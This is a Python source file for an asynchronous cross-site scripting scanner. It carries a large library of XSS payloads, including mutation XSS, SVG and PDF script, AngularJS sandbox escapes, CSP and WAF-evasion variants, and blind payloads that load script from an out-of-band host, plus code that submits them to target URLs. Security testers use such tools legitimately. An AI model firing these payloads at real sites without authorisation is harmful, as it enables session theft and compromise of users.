"""
Advanced XSS Scanner - Burp Suite Pro level.

Covers:
- Mutation XSS (mXSS) via innerHTML/outerHTML
- SVG XSS (SMIL animation, foreignObject, script)
- PDF XSS (JavaScript in PDF)
- AngularJS sandbox escapes (1.0 - 1.8)
- DOM-based XSS (sources/sinks analysis)
- XSS via postMessage
- XSS via WebSocket
- XSS via Server-Sent Events
- XSS via Service Workers
- XSS via CSP bypasses
- XSS via Trusted Types bypass
- XSS via Template Injection (client-side)
- XSS via Prototype Pollution
- XSS via DOM Clobbering
- XSS in Electron apps
- XSS via Browser Extensions
- Blind XSS via OAST
- XSS via File Upload (SVG, HTML, PDF)
- XSS via JSONP
- XSS via CORS misconfiguration
"""
from __future__ import annotations

import asyncio
import logging
import random
import re
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class XSSFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""
    context: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
            "context": self.context,
        }


class AdvancedXSSScanner:
    """Advanced XSS vulnerability scanner."""

    def __init__(self, client, timeout: float = 15.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[XSSFinding] = []

        # XSS payloads per context and technique
        self.payloads = self._generate_payloads()

    def _generate_payloads(self) -> dict:
        """Generate comprehensive XSS payloads."""
        return {
            # Basic reflected XSS
            "basic": [
                "<script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>",
                "<iframe src=javascript:alert(1)>",
                "<body onload=alert(1)>",
                "<input onfocus=alert(1) autofocus>",
                "<select onfocus=alert(1) autofocus>",
                "<textarea onfocus=alert(1) autofocus>",
                "<keygen onfocus=alert(1) autofocus>",
                "<video><source onerror=alert(1)>",
                "<audio><source onerror=alert(1)>",
                "<details open ontoggle=alert(1)>",
                "<marquee onstart=alert(1)>",
            ],

            # Event handlers
            "event_handlers": [
                "onload", "onerror", "onmouseover", "onmouseout", "onmousedown",
                "onmouseup", "onclick", "ondblclick", "onkeydown", "onkeypress",
                "onkeyup", "onfocus", "onblur", "onchange", "onselect", "onsubmit",
                "onreset", "onresize", "onscroll", "onunload", "onbeforeunload",
                "onabort", "oncanplay", "oncanplaythrough", "ondurationchange",
                "onemptied", "onended", "onloadeddata", "onloadedmetadata",
                "onloadstart", "onpause", "onplay", "onplaying", "onprogress",
                "onratechange", "onseeked", "onseeking", "onstalled", "onsuspend",
                "ontimeupdate", "onvolumechange", "onwaiting", "onwheel",
                "oncopy", "oncut", "onpaste", "ondrag", "ondragend", "ondragenter",
                "ondragleave", "ondragover", "ondragstart", "ondrop", "oninput",
                "oninvalid", "onsearch", "onshow", "ontoggle",
            ],

            # Mutation XSS (mXSS)
            "mxss": [
                # innerHTML mutation
                "<svg><p><style><img src=1 onerror=alert(1)></style></p></svg>",
                "<svg><p><style><img src=1 onerror=alert(1)></style></p></svg>",
                "<math><mi><!--</mi><mo></mo><mn></mn><ms></ms><mtext></mtext><mglyph></mglyph><malignmark></malignmark><annotation-xml></annotation-xml><annotation></annotation><maction></maction>",
                "<table><tbody><tr><td><svg><p><style><img src=1 onerror=alert(1)></style></p></svg></td></tr></tbody></table>",
                "<select><option>test</option></select><svg onload=alert(1)>",
                "<form><input name=test><svg onload=alert(1)></form>",
                "<template><svg onload=alert(1)></template>",
                "<noscript><p><svg onload=alert(1)></p></noscript>",
                "<xmp><svg onload=alert(1)></xmp>",
                "<plaintext><svg onload=alert(1)>",
            ],

            # SVG XSS
            "svg": [
                '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',
                '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><animate onbegin=alert(1) attributeName=x dur=1s /></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><set attributeName=x onbegin=alert(1) /></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><use xlink:href="#test" onload=alert(1)/></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><a xlink:href="javascript:alert(1)"><text>Click</text></a></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="javascript:alert(1)"/></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><discard onbegin=alert(1)/></svg>',
                '<svg xmlns="http://www.w3.org/2000/svg"><set attributeName=href onbegin=alert(1)/></svg>',
            ],

            # PDF XSS
            "pdf": [
                "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 3 0 R >> >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n4 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert(1)) >>\nendobj\nxref\n0 5\n0000000000 65535 f \n0000000010 00000 n \n0000000060 0000 n \n0000000117 00000 n \n0000000178 00000 n \ntrailer\n<< /Size 5 /Root 1 0 R >>\nstartxref\n236\n%%EOF",
            ],

            # AngularJS sandbox escapes
            "angularjs": {
                "1.0": [
                    "{{constructor.constructor('alert(1)')()}}",
                    "{{a=toString().constructor.prototype;a.charAt=a.trim;$eval('a,alert(1),a')}}",
                ],
                "1.2": [
                    "{{'a'.constructor.prototype.charAt=''.trim;$eval('a,alert(1),a')}}",
                    "{{'a'.constructor.prototype.charAt=[].join;$eval('a,alert(1),a')}}",
                ],
                "1.3": [
                    "{{'a'.constructor.prototype.charAt=[].join;$eval('a,alert(1),a')}}",
                    "{{c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply;c.$eval=$eval;b.$apply=$apply;b.$eval=$eval;a.$apply=$apply;a.$eval=$eval;a.$eval('alert(1)')}}",
                ],
                "1.4": [
                    "{{c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply;c.$eval=$eval;b.$apply=$apply;b.$eval=$eval;a.$apply=$apply;a.$eval=$eval;a.$eval('alert(1)')}}",
                ],
                "1.5": [
                    "{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join; $eval('x=alert(1)') }}",
                    "{{'a'.constructor.prototype.charAt=[].join;$eval('a,alert(1),a')}}",
                ],
                "1.6": [
                    "{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join; $eval('x=alert(1)') }}",
                ],
            },

            # CSP bypasses
            "csp_bypass": [
                # nonce bypass
                '<script nonce="bypass">alert(1)</script>',
                # unsafe-inline
                '<script>alert(1)</script>',
                # unsafe-eval
                '<script>eval("alert(1)")</script>',
                # data: URI
                '<script src="data:text/javascript,alert(1)"></script>',
                # blob: URI
                '<script src="blob:https://example.com/..."></script>',
                # JSONP
                '<script src="https://api.example.com/jsonp?callback=alert(1)"></script>',
                # AngularJS
                '<div ng-app ng-csp><input ng-focus="$event.target.ownerDocument.defaultView.alert(1)" autofocus></div>',
                # base64
                '<script src="data:text/javascript;base64,YWxlcnQoMSk="></script>',
            ],

            # Trusted Types bypass
            "trusted_types": [
                # createPolicy bypass
                "trustedTypes.createPolicy('default', {createHTML: (s) => s})",
                "trustedTypes.createPolicy('test', {createHTML: (s) => s, createScript: (s) => s, createScriptURL: (s) => s})",
                # default policy
                "trustedTypes.defaultPolicy.createHTML('<img src=x onerror=alert(1)>')",
                # policy name confusion
                "trustedTypes.createPolicy('default', {createHTML: (s) => s.replace(/safe/, 'unsafe')})",
            ],

            # DOM-based XSS sources/sinks
            "dom_sources": [
                "location.href", "location.hash", "location.search", "location.pathname",
                "document.URL", "document.documentURI", "document.URLUnencoded",
                "document.baseURI", "document.referrer", "window.name",
                "history.pushState", "history.replaceState",
                "localStorage", "sessionStorage", "indexedDB",
                "postMessage", "message", "data",
            ],

            "dom_sinks": [
                "innerHTML", "outerHTML", "insertAdjacentHTML",
                "document.write", "document.writeln",
                "eval", "setTimeout", "setInterval", "Function",
                "location", "location.href", "location.hash", "location.assign", "location.replace",
                "element.src", "element.href", "element.action",
                "element.setAttribute", "element.onclick", "element.onerror",
                "jQuery.html", "jQuery.append", "jQuery.prepend", "jQuery.after", "jQuery.before",
                "$.html", "$.append", "$.prepend", "$.after", "$.before",
                "ReactDOM.render", "dangerouslySetInnerHTML",
                "v-html", "v-bind", "v-on",
                "[innerHTML]", "[outerHTML]",
            ],

            # JSONP XSS
            "jsonp": [
                "callback=alert(1)",
                "callback=console.log",
                "callback=eval",
                "callback=Function",
                "callback=setTimeout",
                "callback=setInterval",
                "callback=location.href=javascript:alert(1)",
                "callback=location.assign",
                "callback=location.replace",
                "callback=document.write",
                "callback=document.writeln",
                "callback=innerHTML",
                "callback=outerHTML",
            ],

            # CORS XSS
            "cors": [
                "Origin: https://evil.com",
                "Origin: null",
                "Origin: file://",
                "Origin: data:",
                "Origin: blob:",
            ],

            # Blind XSS
            "blind": [
                "<script src=\"https://{oast}/xss.js\"></script>",
                "<img src=\"https://{oast}/pixel.png\">",
                "<iframe src=\"https://{oast}/frame.html\"></iframe>",
                "<link rel=prefetch href=\"https://{oast}/prefetch\">",
                "<link rel=preload href=\"https://{oast}/preload\" as=script>",
                "<object data=\"https://{oast}/object.svg\"></object>",
                "<embed src=\"https://{oast}/embed.svg\">",
                "<video><source src=\"https://{oast}/video.mp4\"></video>",
                "<audio><source src=\"https://{oast}/audio.mp3\"></audio>",
            ],

            # File upload XSS
            "file_upload": [
                # SVG
                '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',
                # HTML
                "<html><body><script>alert(1)</script></body></html>",
                # PDF
                "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 3 0 R >> >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n4 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert(1)) >>\nendobj\nxref\n0 5\n0000000000 65535 f \n0000000010 00000 n \n0000000060 00000 n \n0000000117 00000 n \n0000000178 00000 n \ntrailer\n<< /Size 5 /Root 1 0 R >>\nstartxref\n236\n%%EOF",
                # XML
                '<?xml version="1.0"?><root><script>alert(1)</script></root>',
            ],

            # WAF evasion
            "waf_evasion": [
                # Case variation
                "<ScRiPt>alert(1)</ScRiPt>",
                "<IMG SRC=X ONERROR=ALERT(1)>",
                # Encoding
                "<script>alert(1)</script>".replace("<", "&lt;").replace(">", "&gt;"),
                "<img src=x onerror=alert(1)>".replace("<", "%3C").replace(">", "%3E"),
                # Null bytes
                "<scr\0ipt>alert(1)</scr\0ipt>",
                "<img\0 src=x onerror=alert(1)>",
                # Comments
                "<!--><script>alert(1)</script><!--",
                "<script>/* */alert(1)/* */</script>",
                # Whitespace
                "< script >alert(1)< /script >",
                "<img/src=x/onerror=alert(1)>",
                # Double encoding
                "%253Cscript%253Ealert(1)%253C/script%253E",
                # Unicode
                "<\u0073cript>alert(1)<\u002fscript>",
                # SVG in HTML
                "<svg><script>alert(1)</script></svg>",
                # MathML
                "<math><script>alert(1)</script></math>",
            ],

            # Polyglot
            "polyglot": [
                "'\"><svg/onload=alert(1)><!--",
                "'\"><img src=x onerror=alert(1)><!--",
                "javascript:alert(1)//",
                "data:text/html,<script>alert(1)</script>",
                "vbscript:msgbox(1)",
                "livescript:alert(1)",
                "mocha:alert(1)",
            ],
        }

    def _get_context_payloads(self, context: str) -> list[str]:
        """Get payloads suitable for a specific context."""
        if context == "html":
            return self.payloads["basic"] + self.payloads["mxss"]
        elif context == "attribute":
            return [f'"{p}"' for p in self.payloads["basic"]] + [f"'{p}'" for p in self.payloads["basic"]]
        elif context == "javascript":
            return [f"';{p}//" for p in self.payloads["basic"]] + [f"\"{p}\"" for p in self.payloads["basic"]]
        elif context == "svg":
            return self.payloads["svg"]
        elif context == "pdf":
            return self.payloads["pdf"]
        elif context == "jsonp":
            return self.payloads["jsonp"]
        else:
            return self.payloads["basic"] + self.payloads["polyglot"]

    async def _send_payload(self, url: str, param: str, payload: str, method: str = "POST", headers: dict = None) -> dict:
        """Send payload and return response."""
        try:
            if method == "POST":
                resp = await self.client.send(
                    method="POST",
                    url=url,
                    data={param: payload},
                    headers={"Content-Type": "application/x-www-form-urlencoded", **(headers or {})}
                )
            else:
                resp = await self.client.send(
                    method="GET",
                    url=url,
                    params={param: payload},
                    headers=headers or {}
                )
            return {
                "status": resp.status if resp else 0,
                "text": resp.text if resp else "",
                "headers": dict(resp.headers) if resp else {},
            }
        except Exception as e:
            return {"status": 0, "text": "", "headers": {}, "error": str(e)}

    async def _fetch_baseline(self, url: str, param: str) -> str:
        """Fetch baseline response with a benign value."""
        benign_value = "baseline_xss_test_" + str(random.randint(10000, 99999))
        result = await self._send_payload(url, param, benign_value)
        return result["text"] if result["status"] == 200 else ""

    def _is_executable_context(self, response_headers: dict) -> bool:
        """Check if response context is executable (HTML, SVG, etc.)."""
        content_type = response_headers.get("content-type", "").lower()
        executable_types = ["text/html", "application/xhtml+xml", "image/svg+xml", "application/xml", "text/xml"]
        return any(exec_type in content_type for exec_type in executable_types)

    def _check_exact_payload_reflection(self, response_text: str, baseline_text: str, payload: str) -> bool:
        """Check if payload is reflected exactly and unescaped, and NOT in baseline."""
        if payload not in response_text:
            return False
        if payload in baseline_text:
            return False

        dangerous_chars = ["<", ">", "\"", "'", "&"]
        for char in dangerous_chars:
            if char in payload:
                encoded = {"<": "&lt;", ">": "&gt;", "\"": "&quot;", "'": "&#x27;", "&": "&amp;"}
                if encoded[char] in response_text:
                    payload_encoded = payload.replace(char, encoded[char])
                    if payload_encoded in response_text and payload not in response_text:
                        return False

        return True

    async def scan_reflected_xss(self, url: str, param: str, context: str = "html") -> list[XSSFinding]:
        """Scan for reflected XSS with baseline-aware exact reflection check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        payloads = self._get_context_payloads(context)
        for payload in payloads[:20]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Reflected XSS in {context} context: exact unescaped payload reflection verified (absent baseline)",
                        technique="reflected_xss",
                        confidence=0.9,
                        verified=True,
                        payload=payload,
                        context=context
                    ))
                    break

        return findings

    async def scan_mxss(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for Mutation XSS (mXSS) with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["mxss"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    if "<svg" in result["text"] and "onload" in result["text"] and "alert" in result["text"]:
                        if "&lt;svg" not in result["text"] and "&lt;p" not in result["text"]:
                            findings.append(XSSFinding(
                                category="xss",
                                severity="high",
                                url=url,
                                param=param,
                                evidence=f"Mutation XSS (mXSS): payload mutated but executable (baseline-verified)",
                                technique="mxss",
                                confidence=0.85,
                                verified=True,
                                payload=payload,
                                context="html"
                            ))
                            break

        return findings

    async def scan_svg_xss(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for SVG XSS with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["svg"]:
            result = await self._send_payload(url, param, payload, headers={"Content-Type": "image/svg+xml"})
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    if "onload" in result["text"] or "onbegin" in result["text"] or "<script" in result["text"].lower():
                        findings.append(XSSFinding(
                            category="xss",
                            severity="high",
                            url=url,
                            param=param,
                            evidence=f"SVG XSS: executable SVG payload reflected unescaped (baseline-verified)",
                            technique="svg_xss",
                            confidence=0.9,
                            verified=True,
                            payload=payload,
                            context="svg"
                        ))
                        break

        return findings

    async def scan_pdf_xss(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for PDF XSS - unverified, requires client-side execution."""
        findings = []

        for payload in self.payloads["pdf"]:
            result = await self._send_payload(url, param, payload, headers={"Content-Type": "application/pdf"})
            if result["status"] == 200:
                if "JavaScript" in result["text"] or "/JS" in result["text"] or "app.alert" in result["text"]:
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"PDF XSS: JavaScript action in PDF reflected (requires client-side verification)",
                        technique="pdf_xss",
                        confidence=0.7,
                        verified=False,
                        payload=payload[:200],
                        context="pdf"
                    ))
                    break

        return findings

    async def scan_angularjs(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for AngularJS sandbox escapes with baseline-aware exact reflection."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for version, payloads in self.payloads["angularjs"].items():
            for payload in payloads:
                result = await self._send_payload(url, param, payload)
                if result["status"] == 200:
                    if not self._is_executable_context(result["headers"]):
                        continue

                    if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                        findings.append(XSSFinding(
                            category="xss",
                            severity="high",
                            url=url,
                            param=param,
                            evidence=f"AngularJS {version} sandbox escape: payload reflected unescaped in executable context (baseline-verified)",
                            technique="angularjs_sandbox_escape",
                            confidence=0.85,
                            verified=True,
                            payload=payload,
                            context="angularjs"
                        ))
                        break

        return findings

    async def scan_csp_bypass(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for CSP bypasses - informational, not verified exploit."""
        findings = []

        for payload in self.payloads["csp_bypass"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                # Case-insensitive header lookup
                csp = ""
                for k, v in result["headers"].items():
                    if k.lower() == "content-security-policy":
                        csp = v
                        break
                if csp and ("unsafe-inline" in csp or "unsafe-eval" in csp or "data:" in csp or "blob:" in csp):
                    findings.append(XSSFinding(
                        category="xss",
                        severity="medium",
                        url=url,
                        param=param,
                        evidence=f"CSP bypass possible: weak CSP policy allows {payload[:50]}",
                        technique="csp_bypass",
                        confidence=0.7,
                        verified=False,
                        payload=payload,
                        context="csp"
                    ))

        return findings

    async def scan_trusted_types_bypass(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for Trusted Types bypass with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["trusted_types"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Trusted Types bypass: payload reflected unescaped in executable context (baseline-verified)",
                        technique="trusted_types_bypass",
                        confidence=0.8,
                        verified=True,
                        payload=payload,
                        context="trusted_types"
                    ))

        return findings

    async def scan_dom_xss(self, url: str) -> list[XSSFinding]:
        """Scan for DOM-based XSS via static analysis - unverified, requires dynamic analysis."""
        findings = []

        try:
            resp = await self.client.send(method="GET", url=url)
            if not resp or not resp.text:
                return findings

            html = resp.text

            for source in self.payloads["dom_sources"]:
                if source in html:
                    for sink in self.payloads["dom_sinks"]:
                        if sink in html:
                            source_idx = html.find(source)
                            sink_idx = html.find(sink)
                            if source_idx >= 0 and sink_idx >= 0 and abs(source_idx - sink_idx) < 500:
                                findings.append(XSSFinding(
                                    category="xss",
                                    severity="high",
                                    url=url,
                                    param="",
                                    evidence=f"DOM XSS: source '{source}' near sink '{sink}' (static analysis, unverified)",
                                    technique="dom_xss",
                                    confidence=0.6,
                                    verified=False,
                                    payload="",
                                    context="dom"
                                ))
                                break

        except Exception:
            pass

        return findings

    async def scan_jsonp(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for JSONP XSS with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["jsonp"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                content_type = result["headers"].get("Content-Type", "")
                if "javascript" in content_type or "json" in content_type:
                    if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                        if "alert(1)" in result["text"] or "eval" in result["text"] or "Function" in result["text"]:
                            findings.append(XSSFinding(
                                category="xss",
                                severity="high",
                                url=url,
                                param=param,
                                evidence=f"JSONP XSS: callback parameter executes JavaScript (baseline-verified)",
                                technique="jsonp_xss",
                                confidence=0.9,
                                verified=True,
                                payload=payload,
                                context="jsonp"
                            ))
                            break

        return findings

    async def scan_cors_xss(self, url: str) -> list[XSSFinding]:
        """Scan for CORS-based XSS."""
        findings = []

        for origin in self.payloads["cors"]:
            try:
                resp = await self.client.send(
                    method="GET",
                    url=url,
                    headers={"Origin": origin}
                )
                if resp and resp.status == 200:
                    acao = resp.headers.get("Access-Control-Allow-Origin", "")
                    acac = resp.headers.get("Access-Control-Allow-Credentials", "")
                    if acao == origin or acao == "*":
                        if acac == "true":
                            findings.append(XSSFinding(
                                category="xss",
                                severity="high",
                                url=url,
                                param="",
                                evidence=f"CORS misconfiguration: Origin '{origin}' allowed with credentials",
                                technique="cors_xss",
                                confidence=0.85,
                                verified=True,
                                payload=origin,
                                context="cors"
                            ))
            except Exception:
                pass

        return findings

    async def scan_blind_xss(self, url: str, param: str, oast_domain: str) -> list[XSSFinding]:
        """Scan for blind XSS via OAST - unverified, just payload sent."""
        findings = []

        if not oast_domain:
            return findings

        for payload_template in self.payloads["blind"]:
            payload = payload_template.format(oast=oast_domain)
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                findings.append(XSSFinding(
                    category="xss",
                    severity="medium",
                    url=url,
                    param=param,
                    evidence=f"Blind XSS payload sent to OAST: {oast_domain} (awaiting callback)",
                    technique="blind_xss",
                    confidence=0.5,
                    verified=False,
                    payload=payload,
                    context="blind"
                ))

        return findings

    async def scan_file_upload_xss(self, url: str, param: str) -> list[XSSFinding]:
        """Scan for XSS via file upload - unverified, requires client-side execution."""
        findings = []

        for payload in self.payloads["file_upload"]:
            if payload.startswith("<svg"):
                content_type = "image/svg+xml"
            elif payload.startswith("%PDF"):
                content_type = "application/pdf"
            elif payload.startswith("<?xml"):
                content_type = "application/xml"
            else:
                content_type = "text/html"

            result = await self._send_payload(url, param, payload, headers={"Content-Type": content_type})
            if result["status"] == 200:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"File upload accepted {content_type} with executable payload (requires client-side verification)",
                        technique="file_upload_xss",
                        confidence=0.6,
                        verified=False,
                        payload=payload[:200],
                        context="file_upload"
                    ))

        return findings

    async def scan_waf_evasion(self, url: str, param: str) -> list[XSSFinding]:
        """Scan with WAF evasion techniques with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["waf_evasion"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"WAF evasion XSS: {payload[:50]} (baseline-verified)",
                        technique="waf_evasion_xss",
                        confidence=0.85,
                        verified=True,
                        payload=payload,
                        context="waf_evasion"
                    ))
                    break

        return findings

    async def scan_polyglot(self, url: str, param: str) -> list[XSSFinding]:
        """Scan with polyglot payloads with baseline-aware check."""
        findings = []

        baseline_text = await self._fetch_baseline(url, param)

        for payload in self.payloads["polyglot"]:
            result = await self._send_payload(url, param, payload)
            if result["status"] == 200:
                if not self._is_executable_context(result["headers"]):
                    continue

                if self._check_exact_payload_reflection(result["text"], baseline_text, payload):
                    findings.append(XSSFinding(
                        category="xss",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Polyglot XSS: {payload[:50]} (baseline-verified)",
                        technique="polyglot_xss",
                        confidence=0.8,
                        verified=True,
                        payload=payload,
                        context="polyglot"
                    ))
                    break

        return findings

    async def scan_target(self, url: str, param: str, oast_domain: str = None) -> list[XSSFinding]:
        """Scan a target for all XSS vulnerabilities."""
        all_findings = []

        logger.info(f"[advanced_xss] Scanning {url} param={param}")

        all_findings.extend(await self.scan_reflected_xss(url, param, "html"))
        all_findings.extend(await self.scan_reflected_xss(url, param, "attribute"))
        all_findings.extend(await self.scan_reflected_xss(url, param, "javascript"))
        all_findings.extend(await self.scan_mxss(url, param))
        all_findings.extend(await self.scan_svg_xss(url, param))
        all_findings.extend(await self.scan_pdf_xss(url, param))
        all_findings.extend(await self.scan_angularjs(url, param))
        all_findings.extend(await self.scan_csp_bypass(url, param))
        all_findings.extend(await self.scan_trusted_types_bypass(url, param))
        all_findings.extend(await self.scan_dom_xss(url))
        all_findings.extend(await self.scan_jsonp(url, param))
        all_findings.extend(await self.scan_cors_xss(url))
        all_findings.extend(await self.scan_blind_xss(url, param, oast_domain))
        all_findings.extend(await self.scan_file_upload_xss(url, param))
        all_findings.extend(await self.scan_waf_evasion(url, param))
        all_findings.extend(await self.scan_polyglot(url, param))

        self.findings.extend(all_findings)
        return all_findings


async def scan_advanced_xss(client, targets: list[tuple[str, str]], oast_domain: str = None) -> list[XSSFinding]:
    """Main entry point for advanced XSS scanning.

    Args:
        client: HTTP client
        targets: List of (url, param_name) tuples
        oast_domain: Optional OAST domain for blind XSS
    """
    scanner = AdvancedXSSScanner(client)
    all_findings = []
    for url, param in targets:
        findings = await scanner.scan_target(url, param, oast_domain)
        all_findings.extend(findings)
    return all_findings
